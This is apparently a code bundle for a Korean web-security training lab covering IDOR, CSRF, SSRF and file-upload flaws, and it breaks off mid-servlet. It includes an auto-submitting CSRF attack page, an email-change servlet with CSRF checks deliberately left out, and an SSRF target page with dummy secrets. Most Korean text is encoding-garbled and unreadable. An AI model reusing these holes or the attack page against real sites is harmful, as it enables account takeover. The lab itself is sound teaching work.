# security-lab 전체 코드

## 파일 구조
```text
새 볼륨 볼륨에 대한 폴더 경로의 목록입니다.
볼륨 일련 번호가 0000006F 1AA4:8023입니다.
D:.
|   code_bundle.md
|   docker-compose.yml
|   Dockerfile
|   pom.xml
|   
+---.vscode
|       settings.json
|       
+---attacker-site
|       csrf_attack.html
|       
+---internal-admin
|       admin-status.html
|       
+---patch-guide
|       ChangeEmailSafeServlet_old.java.txt
|       ChangeEmailVulnServlet_old.java.txt
|       CsrfSafeFormServlet_old.java.txt
|       FileUploadSafeServlet_old.java.txt
|       FileUploadVulnServlet_old.java.txt
|       IDOR_PATCH.md
|       InternalAdminServlet_old.java.txt
|       OrderDetailServlet_old.java.txt
|       OrderListServlet_old.java.txt
|       SsrfPreviewSafeServlet_old.java.txt
|       SsrfPreviewVulnServlet_old.java.txt
|       
+---src
|   \---main
|       +---java
|       |   \---com
|       |       \---example
|       |           \---securitylab
|       |                   ChangeEmailServlet.java
|       |                   CsrfProfileServlet.java
|       |                   FileUploadServlet.java
|       |                   IdorOrderDetailServlet.java
|       |                   LoginServlet.java
|       |                   LogoutServlet.java
|       |                   Order.java
|       |                   OrderRepository.java
|       |                   PublicNewsServlet.java
|       |                   ResetEmailServlet.java
|       |                   SsrfLabServlet.java
|       |                   SsrfPreviewServlet.java
|       |                   UploadLabServlet.java
|       |                   UserProfileRepository.java
|       |                   
|       +---resources
|       \---webapp
|           |   home.jsp
|           |   index.jsp
|           |   login.jsp
|           |   
|           \---WEB-INF
|                   web.xml
|                   
\---target
    |   security-lab.war
    |   
    +---classes
    |   \---com
    |       \---example
    |           \---securitylab
    |                   ChangeEmailServlet.class
    |                   CsrfProfileServlet.class
    |                   FileUploadServlet.class
    |                   IdorOrderDetailServlet.class
    |                   LoginServlet.class
    |                   LogoutServlet.class
    |                   Order.class
    |                   OrderRepository.class
    |                   PublicNewsServlet.class
    |                   ResetEmailServlet.class
    |                   SsrfLabServlet.class
    |                   SsrfPreviewServlet$FetchResult.class
    |                   SsrfPreviewServlet$PreviewData.class
    |                   SsrfPreviewServlet.class
    |                   UploadLabServlet.class
    |                   UserProfileRepository.class
    |                   
    +---generated-sources
    |   \---annotations
    +---maven-archiver
    |       pom.properties
    |       
    +---maven-status
    |   \---maven-compiler-plugin
    |       \---compile
    |           \---default-compile
    |                   createdFiles.lst
    |                   inputFiles.lst
    |                   
    \---security-lab
        |   home.jsp
        |   index.jsp
        |   login.jsp
        |   
        +---attacker
        |       csrf_attack.html
        |       csrf_attack_safe.html
        |       
        +---META-INF
        \---WEB-INF
            |   web.xml
            |   
            \---classes
                \---com
                    \---example
                        \---securitylab
                                ChangeEmailSafeServlet.class
                                ChangeEmailVulnServlet.class
                                CsrfProfileServlet.class
                                CsrfSafeFormServlet.class
                                FileUploadSafeServlet.class
                                FileUploadVulnServlet.class
                                InternalAdminServlet.class
                                LoginServlet.class
                                LogoutServlet.class
                                Order.class
                                OrderDetailServlet$SafeOrderDetailServlet.class
                                OrderDetailServlet$VulnerableOrderDetailServlet.class
                                OrderDetailServlet.class
                                OrderListServlet.class
                                OrderRepository.class
                                PublicNewsServlet.class
                                ResetEmailServlet.class
                                SsrfLabServlet.class
                                SsrfPreviewSafeServlet$FetchResult.class
                                SsrfPreviewSafeServlet.class
                                SsrfPreviewVulnServlet$FetchResult.class
                                SsrfPreviewVulnServlet.class
                                UploadLabServlet.class
                                UserProfileRepository.class
                                
```

## pom.xml
```xml
<project xmlns="http://maven.apache.org/POM/4.0.0"
         xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
         xsi:schemaLocation="http://maven.apache.org/POM/4.0.0 https://maven.apache.org/xsd/maven-4.0.0.xsd">

    <modelVersion>4.0.0</modelVersion>

    <groupId>com.example.securitylab</groupId>
    <artifactId>security-lab</artifactId>
    <version>1.0-SNAPSHOT</version>
    <packaging>war</packaging>

    <name>security-lab</name>

    <properties>
        <maven.compiler.source>17</maven.compiler.source>
        <maven.compiler.target>17</maven.compiler.target>
        <project.build.sourceEncoding>UTF-8</project.build.sourceEncoding>
    </properties>

    <dependencies>
        <!-- Tomcat 9??javax.servlet 湲곕컲 -->
        <dependency>
            <groupId>javax.servlet</groupId>
            <artifactId>javax.servlet-api</artifactId>
            <version>4.0.1</version>
            <scope>provided</scope>
        </dependency>
    </dependencies>

    <build>
        <finalName>security-lab</finalName>

        <plugins>
            <!-- Java 17?먯꽌 WAR 鍮뚮뱶 ?ㅻ쪟 諛⑹???-->
            <plugin>
                <groupId>org.apache.maven.plugins</groupId>
                <artifactId>maven-war-plugin</artifactId>
                <version>3.4.0</version>
            </plugin>
        </plugins>
    </build>
</project>
```

## Dockerfile
```dockerfile
FROM maven:3.9-eclipse-temurin-17 AS build

WORKDIR /app

COPY pom.xml .
COPY src ./src

RUN mvn clean package -DskipTests


FROM tomcat:9.0-jdk17-temurin

RUN rm -rf /usr/local/tomcat/webapps/*

COPY --from=build /app/target/security-lab.war /usr/local/tomcat/webapps/security-lab.war

EXPOSE 8080

CMD ["catalina.sh", "run"]
```

## docker-compose.yml
```yaml
services:
  web-app:
    build: .
    container_name: security-lab-web
    ports:
      - "8080:8080"
    depends_on:
      - attacker-site
      - internal-admin

  attacker-site:
    image: nginx:alpine
    container_name: security-lab-attacker
    ports:
      - "9090:80"
    volumes:
      - ./attacker-site:/usr/share/nginx/html:ro

  internal-admin:
    image: nginx:alpine
    container_name: security-lab-internal-admin
    expose:
      - "80"
    volumes:
      - ./internal-admin:/usr/share/nginx/html:ro
```

## attacker-site\csrf_attack.html
```html
<!DOCTYPE html>
<html lang="ko">
<head>
    <meta charset="UTF-8">
    <title>CSRF 怨듦꺽???섏씠吏</title>
    <style>
        body {
            margin: 0;
            font-family: Arial, "Malgun Gothic", sans-serif;
            background: #f4f6f8;
            color: #222;
        }

        .top-bar {
            background: #cf1322;
            color: white;
            padding: 22px 40px;
            font-size: 26px;
            font-weight: bold;
        }

        .container {
            max-width: 800px;
            margin: 40px auto;
            padding: 0 20px;
        }

        .card {
            background: white;
            border-radius: 12px;
            box-shadow: 0 4px 14px rgba(0,0,0,0.08);
            padding: 32px;
        }

        .warning {
            background: #fff1f0;
            border: 1px solid #ffccc7;
            border-radius: 10px;
            padding: 18px 20px;
            color: #cf1322;
            font-weight: bold;
            margin-top: 20px;
        }
    </style>
</head>
<body>
    <div class="top-bar">CSRF 怨듦꺽???섏씠吏</div>

    <div class="container">
        <div class="card">
            <h1>?대찓??蹂寃??붿껌 ?먮룞 ?꾩넚</h1>
            <p>???섏씠吏???뺤긽 ?ъ씠?몄? 遺꾨━??怨듦꺽???ъ씠?몄엯?덈떎.</p>
            <p>?섏씠吏 ?묒냽 ??1珥???濡쒓렇???ъ슜?먯쓽 ?대찓??蹂寃??붿껌???먮룞 ?꾩넚?⑸땲??</p>

            <div class="warning">
                newEmail=attacker@test.com ?붿껌 ?꾩넚 以?..
            </div>

            <form id="csrfForm" action="http://localhost:8080/security-lab/csrf/change-email" method="post">
                <input type="hidden" name="newEmail" value="attacker@test.com">
            </form>
        </div>
    </div>

    <script>
        setTimeout(function () {
            document.getElementById("csrfForm").submit();
        }, 1000);
    </script>
</body>
</html>
```

## internal-admin\admin-status.html
```html
<!DOCTYPE html>
<html lang="ko">
<head>
    <meta charset="UTF-8">
    <title>Internal Admin Dashboard</title>
    <meta name="description" content="?대? 愿由ъ옄 ?꾩슜 ?쒖뒪????쒕낫?쒖엯?덈떎. ?쒕쾭 ?곹깭? ?대? ?섍꼍蹂???뺣낫媛 ?ы븿?섏뼱 ?덉뒿?덈떎.">

    <style>
        body {
            margin: 0;
            font-family: Consolas, "Malgun Gothic", monospace;
            background: #111827;
            color: #e5e7eb;
        }

        .header {
            background: #1f2937;
            border-bottom: 1px solid #374151;
            padding: 18px 28px;
        }

        .header h1 {
            margin: 0;
            font-size: 24px;
            color: #f9fafb;
        }

        .header p {
            margin: 6px 0 0 0;
            color: #9ca3af;
            font-size: 13px;
        }

        .container {
            padding: 24px;
        }

        .warning {
            background: #7f1d1d;
            border: 1px solid #ef4444;
            color: #fee2e2;
            padding: 14px 16px;
            margin-bottom: 20px;
            font-weight: bold;
        }

        .grid {
            display: grid;
            grid-template-columns: repeat(3, 1fr);
            gap: 14px;
            margin-bottom: 22px;
        }

        .metric {
            background: #1f2937;
            border: 1px solid #374151;
            padding: 18px;
        }

        .metric-title {
            color: #9ca3af;
            font-size: 13px;
            margin-bottom: 8px;
        }

        .metric-value {
            font-size: 28px;
            font-weight: bold;
            color: #f9fafb;
        }

        .green {
            color: #22c55e;
        }

        .red {
            color: #ef4444;
        }

        .panel {
            background: #1f2937;
            border: 1px solid #374151;
            margin-bottom: 22px;
        }

        .panel-title {
            padding: 14px 16px;
            border-bottom: 1px solid #374151;
            font-weight: bold;
            color: #f9fafb;
        }

        table {
            width: 100%;
            border-collapse: collapse;
        }

        th, td {
            text-align: left;
            padding: 12px 16px;
            border-bottom: 1px solid #374151;
            font-size: 14px;
        }

        th {
            color: #9ca3af;
            width: 240px;
        }

        .secret {
            color: #fca5a5;
            font-weight: bold;
        }

        .token {
            color: #facc15;
            font-weight: bold;
        }

        .footer {
            color: #6b7280;
            font-size: 12px;
            margin-top: 20px;
        }
    </style>
</head>
<body>

    <div class="header">
        <h1>Internal Admin Dashboard</h1>
        <p>internal-admin / private docker network only</p>
    </div>

    <div class="container">

        <div class="warning">
            WARNING: This page is intended for internal administrators only.
        </div>

        <div class="grid">
            <div class="metric">
                <div class="metric-title">CPU Usage</div>
                <div class="metric-value">78%</div>
            </div>

            <div class="metric">
                <div class="metric-title">Memory Usage</div>
                <div class="metric-value">64%</div>
            </div>

            <div class="metric">
                <div class="metric-title">Disk Usage</div>
                <div class="metric-value">41%</div>
            </div>
        </div>

        <div class="panel">
            <div class="panel-title">System Status</div>
            <table>
                <tr>
                    <th>adminServer</th>
                    <td>internal-admin</td>
                </tr>
                <tr>
                    <th>dbStatus</th>
                    <td><span class="green">??RUNNING</span></td>
                </tr>
                <tr>
                    <th>cacheStatus</th>
                    <td><span class="green">??ACTIVE</span></td>
                </tr>
                <tr>
                    <th>debugMode</th>
                    <td><span class="red">true</span></td>
                </tr>
                <tr>
                    <th>lastBackup</th>
                    <td>2026-07-02 10:40:31</td>
                </tr>
            </table>
        </div>

        <div class="panel">
            <div class="panel-title">Environment Variables</div>
            <table>
                <tr>
                    <th>DB_HOST</th>
                    <td>internal-db</td>
                </tr>
                <tr>
                    <th>DB_USER</th>
                    <td>admin</td>
                </tr>
                <tr>
                    <th>DB_PASSWORD</th>
                    <td class="secret">FAKE_DB_PASSWORD_FOR_LAB</td>
                </tr>
                <tr>
                    <th>AWS_ACCESS_KEY_ID</th>
                    <td class="secret">FAKE_AWS_ACCESS_KEY_FOR_LAB</td>
                </tr>
                <tr>
                    <th>AWS_SECRET_ACCESS_KEY</th>
                    <td class="secret">FAKE_AWS_SECRET_KEY_FOR_LAB</td>
                </tr>
                <tr>
                    <th>backupToken</th>
                    <td class="token">INTERNAL-BACKUP-2026</td>
                </tr>
            </table>
        </div>

        <div class="footer">
            Internal dashboard response generated for local SSRF security lab. All secrets are dummy values.
        </div>

    </div>

</body>
</html>
```

## src\main\webapp\WEB-INF\web.xml
```xml
<!DOCTYPE web-app PUBLIC
 "-//Sun Microsystems, Inc.//DTD Web Application 2.3//EN"
 "http://java.sun.com/dtd/web-app_2_3.dtd" >

<web-app>
  <display-name>Archetype Created Web Application</display-name>
</web-app>

```

## src\main\webapp\index.jsp
```jsp
<%@ page contentType="text/html; charset=UTF-8" pageEncoding="UTF-8" %>
<%
    String userId = (String) session.getAttribute("userId");
%>
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>Security Lab</title>
</head>
<body>
    <h1>Security Lab</h1>
    <p>??痍⑥빟???ㅼ뒿 ?꾨줈?앺듃</p>

    <hr>

    <%
        if (userId == null) {
    %>
        <p>?꾩옱 濡쒓렇???곹깭媛 ?꾨떃?덈떎.</p>
        <a href="<%= request.getContextPath() %>/login.jsp">濡쒓렇??/a>
    <%
        } else {
    %>
        <p>?꾩옱 濡쒓렇???ъ슜?? <strong><%= userId %></strong></p>
        <a href="<%= request.getContextPath() %>/home.jsp">?덉쑝濡??대룞</a>
        |
        <a href="<%= request.getContextPath() %>/logout">濡쒓렇?꾩썐</a>
    <%
        }
    %>

    <hr>

    <h2>?ㅼ뒿 ?쒕굹由ъ삤</h2>
    <ul>
        <li>IDOR ?쒕굹由ъ삤 - 以鍮??덉젙</li>
        <li>CSRF ?쒕굹由ъ삤 - 以鍮??덉젙</li>
        <li>SSRF ?쒕굹由ъ삤 - 以鍮??덉젙</li>
        <li>?뚯씪 ?낅줈??痍⑥빟???쒕굹由ъ삤 - 以鍮??덉젙</li>
    </ul>
</body>
</html>
```

## src\main\webapp\login.jsp
```jsp
<%@ page contentType="text/html; charset=UTF-8" pageEncoding="UTF-8" %>
<!DOCTYPE html>
<html lang="ko">
<head>
    <meta charset="UTF-8">
    <title>Security Lab - Login</title>

    <style>
        body {
            margin: 0;
            font-family: Arial, "Malgun Gothic", sans-serif;
            background: #f4f6f8;
            color: #222;
        }

        .top-bar {
            background: #0b78b6;
            color: white;
            padding: 24px 40px;
            font-size: 28px;
            font-weight: bold;
        }

        .container {
            max-width: 520px;
            margin: 60px auto;
            padding: 0 24px;
        }

        .card {
            background: white;
            border-radius: 14px;
            box-shadow: 0 4px 14px rgba(0, 0, 0, 0.08);
            padding: 36px;
        }

        .title {
            margin: 0 0 8px 0;
            font-size: 32px;
        }

        .subtitle {
            margin: 0 0 30px 0;
            color: #666;
            line-height: 1.5;
        }

        .error-box {
            background: #fff1f0;
            border: 1px solid #ffccc7;
            color: #cf1322;
            padding: 14px 16px;
            border-radius: 8px;
            font-weight: bold;
            margin-bottom: 22px;
        }

        .form-group {
            margin-bottom: 18px;
        }

        label {
            display: block;
            font-weight: bold;
            margin-bottom: 8px;
        }

        input {
            width: 100%;
            box-sizing: border-box;
            padding: 12px 14px;
            border: 1px solid #cfd8dc;
            border-radius: 8px;
            font-size: 15px;
        }

        input:focus {
            outline: none;
            border-color: #0b78b6;
            box-shadow: 0 0 0 3px rgba(11, 120, 182, 0.12);
        }

        .login-btn {
            width: 100%;
            padding: 13px 18px;
            background: #0b78b6;
            color: white;
            border: none;
            border-radius: 8px;
            font-size: 16px;
            font-weight: bold;
            cursor: pointer;
        }

        .login-btn:hover {
            background: #09699f;
        }

        .test-account {
            margin-top: 28px;
            padding: 18px 20px;
            background: #f8fafc;
            border: 1px solid #e1e7ec;
            border-radius: 10px;
        }

        .test-account-title {
            font-weight: bold;
            margin-bottom: 10px;
        }

        .test-account ul {
            margin: 0;
            padding-left: 20px;
            line-height: 1.8;
        }

        .nav {
            margin-top: 26px;
            text-align: center;
        }

        .nav a {
            color: #0b78b6;
            text-decoration: none;
            font-weight: bold;
        }

        .nav a:hover {
            text-decoration: underline;
        }
    </style>
</head>
<body>

    <div class="top-bar">
        Security Lab
    </div>

    <div class="container">
        <div class="card">
            <h1 class="title">濡쒓렇??/h1>
            <p class="subtitle">
                ??蹂댁븞?쎌젏 ?ㅼ뒿??吏꾪뻾?섍린 ?꾪빐 ?뚯뒪??怨꾩젙?쇰줈 濡쒓렇?명빀?덈떎.
            </p>

            <%
                String error = request.getParameter("error");
                if ("1".equals(error)) {
            %>
                <div class="error-box">
                    ?꾩씠???먮뒗 鍮꾨?踰덊샇媛 ?щ컮瑜댁? ?딆뒿?덈떎.
                </div>
            <%
                }
            %>

            <form action="<%= request.getContextPath() %>/login" method="post">
                <div class="form-group">
                    <label for="userId">?꾩씠??/label>
                    <input type="text" id="userId" name="userId" placeholder="?꾩씠?붾? ?낅젰?섏꽭?? autocomplete="username">
                </div>

                <div class="form-group">
                    <label for="password">鍮꾨?踰덊샇</label>
                    <input type="password" id="password" name="password" placeholder="鍮꾨?踰덊샇瑜??낅젰?섏꽭?? autocomplete="current-password">
                </div>

                <button class="login-btn" type="submit">濡쒓렇??/button>
            </form>

            <div class="test-account">
                <div class="test-account-title">?뚯뒪??怨꾩젙</div>
                <ul>
                    <li><strong>alice</strong> / alice1234</li>
                    <li><strong>bob</strong> / bob1234</li>
                </ul>
            </div>

            <div class="nav">
                <a href="<%= request.getContextPath() %>/index.jsp">硫붿씤?쇰줈</a>
            </div>
        </div>
    </div>

</body>
</html>
```

## src\main\webapp\home.jsp
```jsp
<%@ page contentType="text/html; charset=UTF-8" pageEncoding="UTF-8" %>
<%
    String userId = (String) session.getAttribute("userId");

    if (userId == null) {
        response.sendRedirect(request.getContextPath() + "/login.jsp");
        return;
    }
%>
<!DOCTYPE html>
<html lang="ko">
<head>
    <meta charset="UTF-8">
    <title>Security Lab - Home</title>

    <style>
        body {
            margin: 0;
            font-family: Arial, "Malgun Gothic", sans-serif;
            background: #f4f6f8;
            color: #222;
        }

        .top-bar {
            background: #0b78b6;
            color: white;
            padding: 24px 40px;
            font-size: 28px;
            font-weight: bold;
        }

        .container {
            max-width: 1000px;
            margin: 40px auto;
            padding: 0 24px;
        }

        .card {
            background: white;
            border-radius: 14px;
            box-shadow: 0 4px 14px rgba(0, 0, 0, 0.08);
            padding: 36px;
        }

        .user-badge {
            display: inline-block;
            background: #eef6fb;
            color: #0b5f8f;
            padding: 8px 16px;
            border-radius: 20px;
            font-weight: bold;
            margin-bottom: 28px;
        }

        .title {
            margin: 0 0 8px 0;
            font-size: 32px;
        }

        .subtitle {
            margin: 0 0 30px 0;
            color: #666;
            font-size: 16px;
        }

        .section-title {
            font-size: 24px;
            margin: 30px 0 20px 0;
            border-left: 6px solid #0b78b6;
            padding-left: 12px;
        }

        .menu-grid {
            display: grid;
            grid-template-columns: repeat(2, minmax(0, 1fr));
            gap: 18px;
            margin-top: 20px;
        }

        .menu-card {
            display: block;
            padding: 22px;
            border-radius: 12px;
            background: #ffffff;
            border: 1px solid #d9e2ec;
            text-decoration: none;
            color: #222;
            transition: 0.15s ease;
        }

        .menu-card:hover {
            transform: translateY(-3px);
            box-shadow: 0 6px 16px rgba(0, 0, 0, 0.10);
            border-color: #0b78b6;
        }

        .menu-number {
            display: inline-block;
            background: #0b78b6;
            color: white;
            font-weight: bold;
            padding: 5px 10px;
            border-radius: 8px;
            margin-bottom: 14px;
        }

        .menu-title {
            font-size: 20px;
            font-weight: bold;
            margin-bottom: 8px;
        }

        .menu-desc {
            color: #666;
            line-height: 1.5;
            font-size: 14px;
        }

        .logout-area {
            margin-top: 34px;
            padding-top: 24px;
            border-top: 1px solid #e5e8eb;
        }

        .logout-btn {
            display: inline-block;
            padding: 11px 18px;
            background: #6c757d;
            color: white;
            border-radius: 8px;
            text-decoration: none;
            font-weight: bold;
        }

        .logout-btn:hover {
            background: #5a6268;
        }

        @media (max-width: 700px) {
            .menu-grid {
                grid-template-columns: 1fr;
            }

            .top-bar {
                font-size: 24px;
                padding: 20px 24px;
            }

            .card {
                padding: 26px;
            }
        }
    </style>
</head>
<body>

    <div class="top-bar">
        Security Lab
    </div>

    <div class="container">
        <div class="card">
            <div class="user-badge">
                ?꾩옱 濡쒓렇???ъ슜?? <%= userId %>
            </div>

            <h1 class="title">??蹂댁븞?쎌젏 ?ㅼ뒿</h1>
            <p class="subtitle">
                痍⑥빟??湲곕뒫??吏곸젒 ?ㅽ뻾?섍퀬, 肄붾뱶 ?섏젙 ??諛⑹뼱 ?깃났 ?щ?瑜??뺤씤?섎뒗 援먯쑁???ㅼ뒿 ?섍꼍?낅땲??
            </p>

            <h2 class="section-title">?ㅼ뒿 硫붾돱</h2>

            <div class="menu-grid">

                <a class="menu-card" href="<%= request.getContextPath() %>/idor/detail?orderId=1001">
                    <div class="menu-number">01</div>
                    <div class="menu-title">IDOR</div>
                    <div class="menu-desc">
                        二쇰Ц ?곸꽭 ?섏씠吏?먯꽌 orderId 媛믪쓣 蹂寃쏀븯???ㅻⅨ ?ъ슜?먯쓽 二쇰Ц ?뺣낫 ?묎렐 媛???щ?瑜??뺤씤?⑸땲??
                    </div>
                </a>

                <a class="menu-card" href="<%= request.getContextPath() %>/csrf/profile">
                    <div class="menu-number">02</div>
                    <div class="menu-title">CSRF</div>
                    <div class="menu-desc">
                        怨듦꺽???섏씠吏媛 濡쒓렇???ъ슜?먯쓽 ?대찓??蹂寃??붿껌???꾩“?????덈뒗吏 ?뺤씤?⑸땲??
                    </div>
                </a>

                <a class="menu-card" href="<%= request.getContextPath() %>/ssrf/lab">
                    <div class="menu-number">03</div>
                    <div class="menu-title">SSRF</div>
                    <div class="menu-desc">
                        URL 誘몃━蹂닿린 湲곕뒫???듯빐 ?쒕쾭媛 ?대? 愿由ъ옄 ?섏씠吏???묎렐?섎뒗吏 ?뺤씤?⑸땲??
                    </div>
                </a>

                <a class="menu-card" href="<%= request.getContextPath() %>/upload/lab">
                    <div class="menu-number">04</div>
                    <div class="menu-title">?뚯씪 ?낅줈??痍⑥빟??/div>
                    <div class="menu-desc">
                        ?대?吏媛 ?꾨땶 ?뚯씪???낅줈?쒕릺怨??뱀뿉??吏곸젒 ?묎렐 媛?ν븳吏 ?뺤씤?⑸땲??
                    </div>
                </a>

            </div>

            <div class="logout-area">
                <a class="logout-btn" href="<%= request.getContextPath() %>/logout">濡쒓렇?꾩썐</a>
            </div>
        </div>
    </div>

</body>
</html>
```

## D:\security-lab-work\security-lab\src\main\java\com\example\securitylab\ChangeEmailServlet.java
```java
package com.example.securitylab;

import java.io.IOException;
import java.io.PrintWriter;

import javax.servlet.ServletException;
import javax.servlet.annotation.WebServlet;
import javax.servlet.http.HttpServlet;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import javax.servlet.http.HttpSession;

@WebServlet("/csrf/change-email")
public class ChangeEmailServlet extends HttpServlet {

    @Override
    protected void doPost(HttpServletRequest request, HttpServletResponse response)
            throws ServletException, IOException {

        request.setCharacterEncoding("UTF-8");
        response.setContentType("text/html; charset=UTF-8");

        HttpSession session = request.getSession(false);

        if (session == null || session.getAttribute("userId") == null) {
            response.sendRedirect(request.getContextPath() + "/login.jsp");
            return;
        }

        String userId = (String) session.getAttribute("userId");
        String newEmail = request.getParameter("newEmail");

        /*
         * [?쒗걧?댁퐫???곸슜 ?꾩튂]
         *
         * ?꾨옒 CSRF ?좏겙 寃利?肄붾뱶瑜?異붽??섎㈃ CSRF 怨듦꺽??李⑤떒?????덈떎.
         *
         * String sessionToken = (String) session.getAttribute("csrfToken");
         * String requestToken = request.getParameter("csrfToken");
         *
         * if (sessionToken == null || requestToken == null ||
         * !sessionToken.equals(requestToken)) {
         * showForbiddenPage(request, response);
         * return;
         * }
         */

        /*
         * [痍⑥빟 肄붾뱶 ?꾩튂]
         *
         * 臾몄젣??
         * 濡쒓렇???щ?留??뺤씤?섍퀬 ?대찓??蹂寃??붿껌??泥섎━?쒕떎.
         * ???붿껌???ъ슜?먭? ?뺤긽 ?섏씠吏?먯꽌 吏곸젒 蹂대궦 ?붿껌?몄? 寃利앺븯吏 ?딅뒗??
         */
        UserProfileRepository.updateEmail(userId, newEmail);

        response.sendRedirect(request.getContextPath() + "/csrf/profile");
    }

    private void showForbiddenPage(HttpServletRequest request, HttpServletResponse response) throws IOException {
        response.setStatus(HttpServletResponse.SC_FORBIDDEN);

        PrintWriter out = response.getWriter();

        out.println("<!DOCTYPE html>");
        out.println("<html lang='ko'>");
        out.println("<head>");
        out.println("<meta charset='UTF-8'>");
        out.println("<title>CSRF 諛⑹뼱 ?깃났</title>");
        out.println("<style>");
        out.println(
                "body { margin: 0; font-family: Arial, 'Malgun Gothic', sans-serif; background: #f4f6f8; color: #222; }");
        out.println(
                ".top-bar { background: #cf1322; color: white; padding: 22px 40px; font-size: 26px; font-weight: bold; }");
        out.println(".container { max-width: 900px; margin: 40px auto; padding: 0 20px; }");
        out.println(
                ".card { background: white; border-radius: 12px; box-shadow: 0 4px 14px rgba(0,0,0,0.08); padding: 32px; }");
        out.println(
                ".forbidden { padding: 20px; border-radius: 10px; background: #fff1f0; border: 1px solid #ffccc7; color: #cf1322; font-size: 18px; font-weight: bold; }");
        out.println(".nav { margin-top: 28px; }");
        out.println(
                ".nav a { display: inline-block; padding: 10px 16px; border-radius: 8px; background: #0b78b6; color: white; text-decoration: none; font-weight: bold; }");
        out.println("</style>");
        out.println("</head>");
        out.println("<body>");
        out.println("<div class='top-bar'>403 Forbidden</div>");
        out.println("<div class='container'>");
        out.println("<div class='card'>");
        out.println("<div class='forbidden'>CSRF ?좏겙???녾굅???щ컮瑜댁? ?딆븘 ?붿껌??李⑤떒?섏뿀?듬땲??</div>");
        out.println("<p><strong>諛⑹뼱 ?깃났:</strong> 怨듦꺽???섏씠吏?먯꽌 蹂대궦 ?꾩“ ?붿껌? ?쒕쾭媛 諛쒓툒???좏겙???ы븿?섏? 紐삵빐 李⑤떒?⑸땲??</p>");
        out.println("<div class='nav'>");
        out.println("<a href='" + request.getContextPath() + "/csrf/profile'>CSRF ?ㅼ뒿 ?섏씠吏濡?/a>");
        out.println("</div>");
        out.println("</div>");
        out.println("</div>");
        out.println("</body>");
        out.println("</html>");
    }
}
```

## D:\security-lab-work\security-lab\src\main\java\com\example\securitylab\CsrfProfileServlet.java
```java
package com.example.securitylab;

import java.io.IOException;
import java.io.PrintWriter;

import javax.servlet.ServletException;
import javax.servlet.annotation.WebServlet;
import javax.servlet.http.HttpServlet;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import javax.servlet.http.HttpSession;

@WebServlet("/csrf/profile")
public class CsrfProfileServlet extends HttpServlet {

        @Override
        protected void doGet(HttpServletRequest request, HttpServletResponse response)
                        throws ServletException, IOException {

                response.setContentType("text/html; charset=UTF-8");

                HttpSession session = request.getSession(false);

                if (session == null || session.getAttribute("userId") == null) {
                        response.sendRedirect(request.getContextPath() + "/login.jsp");
                        return;
                }

                String userId = (String) session.getAttribute("userId");
                String email = UserProfileRepository.getEmail(userId);

                /*
                 * [?쒗걧?댁퐫???곸슜 ?꾩튂]
                 *
                 * 諛⑹뼱 ?곸슜 ???꾨옒 肄붾뱶瑜??쒖꽦?뷀븯怨?
                 * ?대찓??蹂寃?form??hidden csrfToken input??異붽??쒕떎.
                 *
                 * String csrfToken = java.util.UUID.randomUUID().toString();
                 * session.setAttribute("csrfToken", csrfToken);
                 */

                PrintWriter out = response.getWriter();

                out.println("<!DOCTYPE html>");
                out.println("<html lang='ko'>");
                out.println("<head>");
                out.println("<meta charset='UTF-8'>");
                out.println("<title>CSRF ?ㅼ뒿 - ?대찓??蹂寃?/title>");
                out.println("<style>");
                out.println("body {");
                out.println("    margin: 0;");
                out.println("    font-family: Arial, 'Malgun Gothic', sans-serif;");
                out.println("    background: #f4f6f8;");
                out.println("    color: #222;");
                out.println("}");
                out.println(".top-bar {");
                out.println("    background: #0b78b6;");
                out.println("    color: white;");
                out.println("    padding: 22px 40px;");
                out.println("    font-size: 26px;");
                out.println("    font-weight: bold;");
                out.println("}");
                out.println(".container {");
                out.println("    max-width: 900px;");
                out.println("    margin: 40px auto;");
                out.println("    padding: 0 20px;");
                out.println("}");
                out.println(".card {");
                out.println("    background: white;");
                out.println("    border-radius: 12px;");
                out.println("    box-shadow: 0 4px 14px rgba(0,0,0,0.08);");
                out.println("    padding: 32px;");
                out.println("}");
                out.println(".badge {");
                out.println("    display: inline-block;");
                out.println("    background: #eef6fb;");
                out.println("    color: #0b5f8f;");
                out.println("    padding: 8px 14px;");
                out.println("    border-radius: 20px;");
                out.println("    font-weight: bold;");
                out.println("    margin-right: 8px;");
                out.println("    margin-bottom: 12px;");
                out.println("}");
                out.println(".section-title {");
                out.println("    font-size: 24px;");
                out.println("    margin: 28px 0 18px 0;");
                out.println("    border-left: 6px solid #0b78b6;");
                out.println("    padding-left: 12px;");
                out.println("}");
                out.println(".info-box {");
                out.println("    background: #f8fafc;");
                out.println("    border: 1px solid #e1e7ec;");
                out.println("    border-radius: 10px;");
                out.println("    padding: 18px 20px;");
                out.println("    margin-top: 18px;");
                out.println("}");
                out.println(".email-value {");
                out.println("    font-size: 22px;");
                out.println("    font-weight: bold;");
                out.println("    color: #0b78b6;");
                out.println("    margin-top: 8px;");
                out.println("}");
                out.println(".form-row {");
                out.println("    display: flex;");
                out.println("    gap: 10px;");
                out.println("    margin-top: 14px;");
                out.println("}");
                out.println("input[type='email'] {");
                out.println("    flex: 1;");
                out.println("    padding: 12px 14px;");
                out.println("    border: 1px solid #cfd8dc;");
                out.println("    border-radius: 8px;");
                out.println("    font-size: 15px;");
                out.println("}");
                out.println("button, .btn {");
                out.println("    display: inline-block;");
                out.println("    border: none;");
                out.println("    border-radius: 8px;");
                out.println("    padding: 12px 18px;");
                out.println("    background: #0b78b6;");
                out.println("    color: white;");
                out.println("    font-weight: bold;");
                out.println("    text-decoration: none;");
                out.println("    cursor: pointer;");
                out.println("}");
                out.println(".btn-danger {");
                out.println("    background: #cf1322;");
                out.println("}");
                out.println(".btn-secondary {");
                out.println("    background: #6c757d;");
                out.println("}");
                out.println(".attack-box {");
                out.println("    background: #fff1f0;");
                out.println("    border: 1px solid #ffccc7;");
                out.println("    border-radius: 10px;");
                out.println("    padding: 18px 20px;");
                out.println("    margin-top: 14px;");
                out.println("}");
                out.println(".helper-area {");
                out.println("    margin-top: 32px;");
                out.println("    padding-top: 20px;");
                out.println("    border-top: 1px solid #e5e8eb;");
                out.println("    color: #666;");
                out.println("    font-size: 14px;");
                out.println("}");
                out.println(".helper-title {");
                out.println("    font-weight: bold;");
                out.println("    margin-bottom: 10px;");
                out.println("}");
                out.println(".helper-row {");
                out.println("    display: flex;");
                out.println("    gap: 8px;");
                out.println("    align-items: center;");
                out.println("    flex-wrap: wrap;");
                out.println("}");
